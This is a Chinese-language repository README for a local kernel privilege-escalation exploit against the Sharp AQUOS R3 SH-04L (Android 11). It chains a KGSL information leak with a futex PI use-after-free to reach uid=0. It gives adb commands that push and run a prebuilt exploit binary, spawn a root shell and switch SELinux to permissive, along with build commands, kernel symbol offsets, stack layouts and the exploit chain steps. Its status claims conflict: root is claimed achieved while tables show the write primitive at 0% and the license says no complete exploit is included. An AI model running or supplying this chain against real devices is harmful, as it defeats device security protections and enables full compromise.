<div align="center">

# 🔓 Sharp R3 SH-04L 提权方案

**AQUOS R3 (SH-04L) 无 root 内核提权研究 · CVE-2022-25664 + CVE-2026-43499**

<br/>

![device](https://img.shields.io/badge/device-AQUOS%20R3%20SH--04L-1A73E8?logo=android&logoColor=white)
![soc](https://img.shields.io/badge/SoC-SM8150%20Kars-4285F4)
![kernel](https://img.shields.io/badge/kernel-4.14.190--perf%20%235-0F9D58)
![android](https://img.shields.io/badge/Android-11-3DDC84?logo=android&logoColor=white)
![arch](https://img.shields.io/badge/arch-arm64-607D8B)
![selinux](https://img.shields.io/badge/SELinux-Enforcing-EA4335)

<br/>

![leak](https://img.shields.io/badge/KASLR%20leak-✅%20verified-3DDC84)
![write](https://img.shields.io/badge/write%20primitive-✅%20rb__erase-3DDC84)
![root](https://img.shields.io/badge/root-✅%20achieved%20(uid%3D0)-3DDC84)

</div>

---

> [!NOTE]
> **状态更新（2026-12-29）：已打通，真机拿到 `uid=0` root。**
>
> 新链条见 **[docs/11-lsp-chain.md](docs/11-lsp-chain.md)**（代码 `exploit/src/core/lsp.c`，入口 `--lsp`，
> 二进制 `bin/lsp_gl_arm64`）：
>
> ```
> FUTEX_CMP_REQUEUE_PI -EDEADLK → 悬空 pi_blocked_on
>   → B 线程 sys_rt_sigreturn 把 0x200B vregs 拷到内核栈 T-0x280（盖住 rt_waiter @ T-0x190）
>   → sched_setattr(B) → rt_mutex_adjust_prio_chain [7] rt_mutex_dequeue → rb_erase
>   → *(ashmem_misc.fops) = holder select 栈上的 fake file_operations 表
>   → configfs 任意读写 → 改 cred → uid=0
> ```
>
> 该链**不依赖 KernelSnitch / 不需要内核页**，用 sigreturn 载体一次性解决「载体够不到
> waiter」与「[550] 需要 fake_task」两个卡点（详见文档 §1、§4）。
> 仍待完成：SELinux 域仍为 `u:r:shell:s0`、root 为单进程凭据级（重启恢复）、持久化/su 未做。

---

> [!WARNING]
> **以下为 2026-12-14 的旧链状态（保留作历史记录）。**
> KASLR 泄漏、符号表、栈几何、`sendmsg` 栈载体**全部验证可用**。
> 页获取障碍已解决：KernelSnitch 从「命中率 2.3%」修到「命中率 99%」实测数据：「3/3 成功、`attempt=1`」，
> 见 [docs/05-kernelsnitch-fix.md](docs/05-kernelsnitch-fix.md)。
>
> 写原语的"三堵墙"已被推翻：CVE-2026-43499 的真名是
> **`rtmutex: Use waiter::task instead of current in remove_waiter()`**，
> `pi_blocked_on` 会被**故意留成悬空指针**（UAF），正好指向发起
> `futex_requeue()` 那个线程的栈 —— 而那块栈正是 `sendmsg` 能覆盖的位置。
> 见 [docs/06-ghostlock-mechanism.md](docs/06-ghostlock-mechanism.md)。

---

## 🎯 一句话看板

| | |
|:--|:--|
| 🧩 **目标** | 无 root 条件下提权 → SELinux Permissive |
| 🧨 **入口 A** | CVE-2022-25664（kgsl fence 泄漏）→ **KASLR bypass** |
| 🧨 **入口 B** | CVE-2026-43499（futex PI `rt_mutex_waiter` UAF）→ 写原语 |
| 🏁 **写原语** | `rb_erase` 把受控值写入任意内核地址 |
| 🚧 **卡点** | 只差一步：`FUTEX_CMP_REQUEUE_PI` 制造 `pi_blocked_on` 悬空 UAF |
| 🔑 **最新结论** | 漏洞真名是 `remove_waiter()` 用错 `current`；`pi_blocked_on` 会留下悬空指针，与 `sendmsg` 栈覆盖天然契合 |

---

## 📈 进度总览

```
数据准备   ▰▰▰▰▰▰▰▰▰▰ 100%  符号表 / slide / 栈几何 / 结构体偏移
栈载体     ▰▰▰▰▰▰▰▰▰▰ 100%  sendmsg 不崩，consumer 触发成功
页内载体   ▰▰▰▰▰▰▰▰▰▰ 100%  KernelSnitch 修复后 attempt=1 稳定拿到页
写原语     ░░░░░░░░░░   0%  需换触发路径（msg_msg）
提权       ░░░░░░░░░░   0%
```

| 模块 | 状态 | 关键数据 |
|:--|:--:|:--|
| 内核符号表 | ✅ | 125,751 符号 @ `0xffffff8008080000` |
| KASLR slide | ✅ | 6/6 次开机 2MB 对齐 |
| 结构体偏移 | ✅ | `task_struct` / `cred` / `rt_mutex_waiter` |
| 内核栈几何 | ✅ | `T == sp`，`address=T-0x168`，`waiter=T-0x190` |
| `sendmsg` 栈写 | ✅ | 完整执行不崩 |
| futex 触发 | ✅ | `sched_setattr ret=0` |
| 页内 fake_task | ✅ | `prepare_kernel_page ok attempt=1` |
| `mm_struct` 泄漏 | ✅ | 3/3 成功，`order=3 stride=0x380` |
| `rb_erase` 写原语 | ⬜ | — |
| SELinux → 0 | ⬜ | — |
| cred 提权 | ⬜ | — |

---

## 🚀 完整利用：怎么跑

### ✅ 新链（已打通，推荐）

```bash
adb push bin/lsp_gl_arm64 /data/local/tmp/lsp_gl
adb shell chmod 755 /data/local/tmp/lsp_gl

# 完整链路：uid=0 后退出
adb shell 'cd /data/local/tmp && ./lsp_gl --lsp'

# root 后直接给 root shell
adb shell 'cd /data/local/tmp && printf "id\ngetenforce\nexit\n" | LSP_EXEC_SHELL=1 ./lsp_gl --lsp'

# 关 SELinux（仅内存态，重启恢复）
adb shell 'cd /data/local/tmp && LSPRIV_PERMISSIVE=1 ./lsp_gl --lsp'
```

| 文件 | 内容 |
|---|---|
| **`bin/lsp_gl_arm64`** | 新链编译产物（160 KB），真机验证通过 |
| `exploit/src/core/lsp.c` | 新链全部逻辑（holder / sigreturn 载体 / 三角 futex / 写原语 / fops 窗口 / root） |
| **`docs/11-lsp-chain.md`** | 新链完整技术文档：偏移、payload 布局、写形状、**调试方法与踩坑清单** |

环境变量：`LSP_HOLDER_ONLY=1`（只测 holder）、`LSP_SPIN_TEST=1` / `LSP_CRASH_TEST=1`（载体探针）、
`LSP_EXEC_SHELL=1`、`LSPRIV_PERMISSIVE=1`、`LSPRIV_TARGET_PID=<pid>`。

### 🕰 旧链（2026-12-14，保留作记录，未打通第 12 环）

### 文件

| 路径 | 内容 |
|---|---|
| **`bin/ghostlock_arm64`** | **编译好的 aarch64 可执行文件**（152 KB），直接可推设备运行 |
| `exploit/src/` | 完整源码（24 个文件，含 KernelSnitch 修复、pselect 载体、零写形状） |
| `docs/06-ghostlock-mechanism.md` | 14 节完整技术档案：机制、每一次实测、被推翻的假设 |
| `docs/05-kernelsnitch-fix.md` | KernelSnitch 修复记录（8 个 bug） |
| `tools/find_kallsyms.py` | 从裸 `Image` 手工解析 kallsyms |
| `leak/` | CVE-2022-25664 泄漏工具 |

### 运行

```bash
adb push bin/ghostlock_arm64 /data/local/tmp/
adb shell chmod 755 /data/local/tmp/ghostlock_arm64

# 只验证 mm_struct 泄漏（安全，不触发 PI、不写内核）
adb shell 'cd /data/local/tmp && ./ghostlock_arm64 --leak-only'

# 完整 exploit
adb shell 'cd /data/local/tmp && IMAGE_DELTA=-0x800 PSELECT_SHIFT=-6 ./ghostlock_arm64'
```

### 自己编译

```bash
CC=~/android-ndk/android-ndk-r25c/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang

$CC -O2 -w -Isrc/core -Isrc/devices \
  -DTARGET_CONFIG_H=\"sh04l/target.h\" -DUSE_SENDMSG_CARRIER=1 \
  -fPIE -pie -pthread \
  src/core/main.c src/core/util.c src/core/slide.c src/core/fops.c \
  src/core/pipe_physrw.c src/core/root.c src/core/miniadb.c \
  src/core/umh_root.c src/core/sendmsg_carrier.c \
  src/core/kstack.c src/core/slide_kgsl.c src/core/ghostlock_uaf.c \
  -o ghostlock
```

### 利用链的 12 个环节

| # | 环节 | 实现 | 状态 |
|--:|:--|:--|:--:|
| 1 | KASLR slide | `fit_slide_self()`，锚点 `el0_svc+0x14`（`0x3c94`） | ✅ |
| 2 | `mm_struct` 泄漏 | KernelSnitch，窗口 256 GiB、步长 `0x380`、`order=3` | ✅ |
| 3 | 页地址 | `slab_base = mm & ~0x7fff` | ✅ |
| 4 | 页内容 | `prepare_skb_payload()` 填 `fake_lock`/`fake_task`/`fake_w0` | ✅ |
| 5 | 死锁三角 | waiter 持 `f_pi_chain` / owner 持 `f_pi_target` 并阻塞 / waiter 等 `f_wait` | ✅ |
| 6 | 双方阻塞确认 | 轮询 `/proc/self/task/<tid>/stat` 到 `S` | ✅ |
| 7 | `-EDEADLK` | `FUTEX_CMP_REQUEUE_PI` → `ret=-1 errno=35` | ✅ |
| 8 | 悬空指针 | `remove_waiter` 清错 `current`；`ret≠0` 跳过 `unqueue_me_pi` | ✅ |
| 9 | 载体定位 | `waiter = T-0x190`（`do_futex` 帧底 sp = `T-0x260`，`waiter = sp2+0xd0`） | ✅ |
| 10 | 栈覆盖 | `pselect`(`nfds=320`) 只覆盖 `[T-0x210, T-0x198)`，与 waiter `[T-0x190,T-0x140)` 零重叠 | ⚠️ 调用链通，未命中 |
| 11 | 链触发 | `sched_setattr(waiter_tid)` → `ret=0` | ✅ |
| 12 | **`rb_erase` 写** | **未触发**（判定方法与实测见下方「复核结论」） | ❌ |

**1~11 全部实测通过并记录在案，第 12 环是当前唯一的缺口。**

### 复核结论（2026-12-14，真机 + 源码重建）

> 汇总表：[`audit/CONFIRMED-DATA.md`](audit/CONFIRMED-DATA.md)（已验证 / 未验证 / 已证伪）

> 完整证据：[`audit/AUDIT-GhostLock-SH04L.md`](audit/AUDIT-GhostLock-SH04L.md)、[`audit/README.md`](audit/README.md)

| 结论 | 依据 |
|:--|:--|
| `waiter = T-0x190` 定案 | clang 9.0.8 / 10.0.6 + `kars_defconfig` 两份重建 + 808SH `kernel.elf`，三方一致 |
| 悬空 `pi_blocked_on` 真实存在 | 真机对照：不画栈、只交替 nice 打 `sched_setattr` ⇒ 内核 panic |
| `[550]` 不适用 `sched_setattr` 路径 | 反汇编：`orig_waiter=NULL` ⇒ `cbz x27` 跳过 `task_has_pi_waiters`/`task_top_pi_waiter` |
| 固定 nice 的 `sched_setattr` 空转 | `__sched_setscheduler()` policy+nice 未变时直接 `return 0`，到不了 `rt_mutex_adjust_pi` |
| `pselect` 够不到 waiter | 120 B 可控区 `[T-0x210,T-0x198)`，waiter 在 `[T-0x190,T-0x140)` |
| `KernelSnitch` 只能泄 `current->mm` | `futex_hash(用户地址, mm)` 中唯一内核变量是 `mm` |
| `futex_wake()` 不能唤醒待 requeue 的 waiter | 见到 `q->rt_waiter` 直接 `ret=-EINVAL` |
| `waiter_compact` 应为 1 | 4.14 waiter 是 0x50：`task@0x30/lock@0x38/prio@0x40`，对应 `words_compact` |
| `enforcing` 在 `selinux_state+1` | `struct selinux_state{bool disabled; bool enforcing;}` + `DEVELOP=y` |


### 关键常量（改代码时最容易踩的）

| 项 | 值 | 说明 |
|:--|:--|:--|
| `SH04L_IMAGE_DELTA` | `-0x800` | 808SH 与 SH-04L 的符号差 |
| `MM_STRUCT_SZ` | `0x380` | `ALIGN(0x370, L1_CACHE_BYTES=128)` |
| KernelSnitch 窗口 | 256 GiB | `memstart` 随机化可达 250 GiB |
| `rt_waiter` 偏移 | `T-0x190` | `do_futex` 帧底 sp = `T-0x260`，`waiter = sp2+0xd0` |
| `PSELECT_SHIFT` | `-6` | 仅改 pselect 的 word 落点；pselect 够不到 waiter，见 `docs/03-pselect-cannot-reach-waiter.md` |
| `rt_mutex_waiter` 布局 | `tree_entry 0x00 / pi_tree 0x18 / task 0x30 / lock 0x38 / prio 0x40` | |


---

## 🧠 整体思路

```mermaid
flowchart TD
    A["CVE-2022-25664<br/>kgsl fence 泄漏"] --> B["拿到 kgsl_syncsource_fence_ops<br/>运行时地址"]
    B --> C["slide = leaked - (base+0x172a298) + 0x800<br/>必须 2MB 对齐"]
    C --> D["所有符号地址 = SH04L_SYM(off) + slide"]
    
    E["CVE-2026-43499<br/>futex PI UAF"] --> F["WAIT_REQUEUE_PI<br/>栈上留下 rt_mutex_waiter"]
    F --> G["sendmsg address[] 覆盖<br/>waiter->task / lock / prio"]
    G --> H["sched_setattr 触发<br/>rt_mutex_adjust_prio_chain"]
    H --> I{"p->pi_blocked_on<br/>是否非空？"}
    I -->|否| J["链未启动<br/>ret=0 但无写"]
    I -->|是| N{"requeue 是否保持 true？"}
    N -->|否| J
    N -->|是| K["[11] rb_erase<br/>任意地址写"]
    K --> L["selinux_enforcing = 0"]
    L --> M["cred = init_cred"]
    
    style A fill:#3DDC84,color:#000
    style C fill:#3DDC84,color:#000
    style J fill:#EA4335,color:#fff
    style K fill:#FBBC04,color:#000
```

### 两个 CVE 的分工

| CVE | 作用 | 状态 |
|---|---|---|
| **CVE-2022-25664** | 只读泄漏，给 KASLR slide | ✅ 完全可用 |
| **CVE-2026-43499** | futex PI UAF，给任意写 | 🚧 卡在触发路径 |

---

## ✅ 可以复现的内容

### 1. KASLR slide（完全可用）

```bash
# 1) 取泄漏值
adb shell 'cd /data/local/tmp && MAX_TRIES=30 ./kgslD'

# 2) 算 slide（必须满足 % 0x200000 == 0）
python3 -c "
leaked = 0xffffff9b0a3a9a98   # 换成实际输出
slide  = leaked - (0xffffff8008080000 + 0x172a298) + 0x800
print('slide = %#x  align=%s' % (slide, slide % 0x200000 == 0))
"
```

**实测记录（6 次独立开机，全部 2MB 对齐）**

| boot | 泄漏值 | slide |
|---|---|---|
| 1 | `ffffff981dda9a98` | `0x1814600000` |
| 2 | `ffffff80845a9a98` | `0x7ae00000` |
| 3 | `ffffff9f76fa9a98` | `0x1f6d800000` |
| 4 | `ffffff964d7a9a98` | `0x1644000000` |
| 5 | `ffffff9b0a3a9a98` | `0x1b00c00000` |
| 6 | `ffffff980fba9a98` | `0x1806400000` |

> **快捷方式**（不用等 kgsl）：
> ```bash
> ./gl04 --kstack-dump 2>&1 | grep -o "ip=0x[0-9a-f]*" | grep c94
> # kbase = ip - 0x3c94 ; slide = kbase - 0xffffff8008080000
> ```

### 2. 符号表（完全可用）

见 [tools/find_kallsyms.py](tools/find_kallsyms.py) —— 从裸 arm64 Image 手工解析 kallsyms，
不依赖 `vmlinux-to-elf`。

```bash
python3 tools/find_kallsyms.py kernel_extract.bin --find-sym init_task
```

**四层验证（全部通过）**

| 验证 | 结果 |
|---|---|
| offsets 表 125,751 值单调不减 | ✅ |
| `linux_banner` | `"Linux version 4.14.190..."` ✅ |
| `init_task+0x808` | `"swapper"` ✅ |
| `init_cred` | `usage=4 uid=0 gid=0` ✅ |

### 3. 内核栈几何（反汇编双重确认）

```
sys_sendmsg      sub sp, sp, #0x90
___sys_sendmsg   sub sp, sp, #0x190 ; add x29, sp, #0x140
                 sub x10, x29, #0x88 ; str x10, [x2]    ← address
sys_futex        sub sp, sp, #0x70
do_futex         sub sp, sp, #0x1f0 ; sub x2, x29, #0xc0 ← waiter
```

| 量 | 值 |
|---|---|
| `T` | 进入 `sys_*` 时的 sp（= `stack_base + 0x4000 - 0x140`） |
| `address[]` | `T - 0x168` |
| `waiter` | `T - 0x190` |
| `waiter->task` | `T - 0x160` = `name[0x08]` |
| `waiter->lock` | `T - 0x158` = `name[0x10]` |

---

## 🚧 卡点详解

### 为什么写不出来（三层原因）

#### 第 1 层：[550] 早退

`rtmutex.c:545`（4.14）与 `rtmutex.c:796`（6.12）**逐字相同**：

```c
if (top_waiter) {
    if (!task_has_pi_waiters(task)) goto out_unlock_pi;
    if (top_waiter != task_top_pi_waiter(task)) {
        if (!detect_deadlock) goto out_unlock_pi;   // ← 这里退出
        else requeue = false;
    }
}
```

`top_waiter` = `lock->waiters.rb_leftmost`（可控）
`task_top_pi_waiter(task)` = `task->pi_waiters.rb_leftmost`（**不可控**）

#### 第 2 层：owner 必须可控

Kagerou 的解法（`util.c:640`）：

```c
put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
      fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);   // w0 + 0x18
put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08,
      fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
```

因为 `rb_entry` 反推偏移不同：

```
top_waiter         = rb_entry(w0,        waiter, tree_entry=0x00) = w0
task_top_pi_waiter = rb_entry(w0 + 0x18, waiter, pi_tree=0x18)    = w0
→ 相等！
```

**所以 `owner` 必须是完全可控的 `fake_task`（约 0x8e0 字节）。**

#### 第 3 层：拿不到页

`fake_task` 需要一块「内容可控 + 地址已知」的内核内存。三条途径全失败：

| 途径 | 结果 |
|---|---|
| **KernelSnitch**（futex hash 侧信道） | 修正 `MM_STRUCT_SZ`(0x370) 和窗口(6GiB) 后仍 24 次失败 |
| **`/proc/self/pagemap`** | `present=1` 但 `pfn=0`（Android 清零） |
| **kgsl 页** | IOVA，非内核线性映射页 |

---

## 📁 仓库结构

```
Sharp_R3_SH_04L提权方案/
├── README.md                       ← 本文件
├── docs/
│   ├── 01-kgsl-leak.md             ★ kgsl 泄漏完整推导 + 跨开机验证
│   ├── 02-integration.md           ← 接入报告、7 个 bug 修法
│   └── 03-full-handoff.md          ★ 31 节完整技术档案（最重要）
├── leak/
│   ├── slide_kgsl.c                ← slide 计算（含双锚点自检）
│   └── src/                        ← kgsl 泄漏源码（adreno_kernel 等）
├── exploit/                        ← GhostLock 移植（占位，见 docs/03）
└── tools/
    └── find_kallsyms.py            ← 裸 Image 手工解析 kallsyms
```

---

## 🔧 已修复的 8 个真实问题

每一个都让运行时行为发生了**可观测变化**。

| # | 问题 | 症状 → 修复后 |
|---|---|---|
| 1 | 漏 `-DUSE_SENDMSG_CARRIER=1` | 静默退回 pselect → 走 sendmsg |
| 2 | `rb_erase` parent 颜色需红色 | 把 `target-8` 当树根遍历崩溃 → 跳过 rebalance |
| 3 | `OWNER_SELF` 默认 `init_task` | 动全局 `pi_waiters` → 改 `empty_zero_page` |
| 4 | `KSTACK_T_OFFSET` 0x190 → **0x140** | `T` 偏小 0x50 → `T == sp` |
| 5 | `namelen` 128 覆盖 `x29` | 一写就崩 → `namelen=96` 不崩 |
| 6 | `fake_lock` 在 `name[]` 越界 | 越界写 → 搬进 `ctl[]` |
| 7 | `owner.pi_waiters` 不可控 | 定位到 `[550]` 早退 |
| 8 | **`MM_STRUCT_SZ` 0x3c0 → 0x370** | 卡住 7 分钟 → 快速失败 |

> 第 8 项是编译期实测的：`sizeof(struct mm_struct) = 0x370`（用设备真实 `.config`）。

---

## 🚀 复现步骤

### 环境

| 项 | 值 |
|---|---|
| 设备 | AQUOS R3 SH-04L（SM8150 / Kars） |
| 内核 | `4.14.190-perf #5 SMP PREEMPT Mon Apr 26 05:07:29 JST 2021` |
| Android | 11 / build `03.00.01` |
| SELinux | Enforcing |
| 进程 | `uid=2000(shell)`，`/dev/kgsl-3d0` 0666 |

### 编译

```bash
CC=~/android-ndk/android-ndk-r25c/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang

# kgsl 泄漏工具
$CC -O3 -D_GNU_SOURCE=1 -DKERNEL_BRANCH=KERNEL_4 \
  -include leak/src/android_compat.h -I leak/src \
  -o kgsl25664-4 leak/src/adreno_kernel.c leak/src/adreno_cmd.c leak/src/kgsl_utils.c
```

### 运行

```bash
adb push kgsl25664-4 /data/local/tmp/kgslD
adb shell chmod 755 /data/local/tmp/kgslD
adb shell 'cd /data/local/tmp && MAX_TRIES=30 ./kgslD'
```

---

## ⚠️ 关键数据速查

```
# 镜像
_text                       0xffffff8008080000
符号数                      125,751

# SH-04L vs 808SH 固定偏差（跨开机验证）
SH04L_IMAGE_DELTA           -0x800

# kgsl 锚点
kgsl_syncsource_fence_ops   0x172a298
kgsl_sync_fence_ops         0x172a250   （相差 0x48）

# 关键符号偏移（808SH kallsyms，需经 SH04L_SYM 施加 delta）
init_task                   0x259cb80
init_cred                   0x25ade40
selinux_enforcing           0x2822308   ← enforcing 在 +0（DISABLE=n, DEVELOP=y）
ashmem_fops                 0x1796b08   ← 不是文档说的 0x1795308
ashmem_misc                 0x26e10f8

# 内核栈
el0_svc                     0x3c80       （采样窗口）
T = sp @ sys_* 入口         stack_base + 0x4000 - 0x140
sendmsg address             T - 0x168
futex waiter                T - 0x190

# 4.14 结构体
sizeof(mm_struct)           0x370   ← 实测量，非 0x3c0
task_struct.cred            0x800
task_struct.real_cred       0x7f8
task_struct.pi_waiters      0x8d0
task_struct.pi_blocked_on   0x8e8
```

---

## 📜 出处与许可

| | |
|:--|:--|
| 📦 **kgsl 泄漏** | [github/securitylab](https://github.com/github/securitylab) SecurityExploits（MIT） |
| 📦 **GhostLock** | [NebuSec/CyberMeowfia](https://github.com/NebuSec/CyberMeowfia)（Apache-2.0） |
| 📦 **SH-04L 移植** | [BaicaiD/Star-sh04l](https://github.com/BaicaiD/Star-sh04l)（GPL-3.0） |
| 📦 **4.14 参考** | [yijiacloud/GhostLock-OPPO-PCKM00](https://github.com/yijiacloud/GhostLock-OPPO-PCKM00)（Apache-2.0） |
| ⚖️ **本仓库** | 研究记录，不含可用完整 exploit |

> [!CAUTION]
> **仅供自有设备的安全研究。** 内核提权会破坏设备完整性保护，
> 可能导致变砖、丢数据、失去保修。请自行承担风险，**不要用于他人设备**。

<div align="center">
<br/>
<sub>Made with 🔬 for AQUOS R3 SH-04L · 数据以 <code>docs/03-full-handoff.md</code> 为准</sub>
</div>
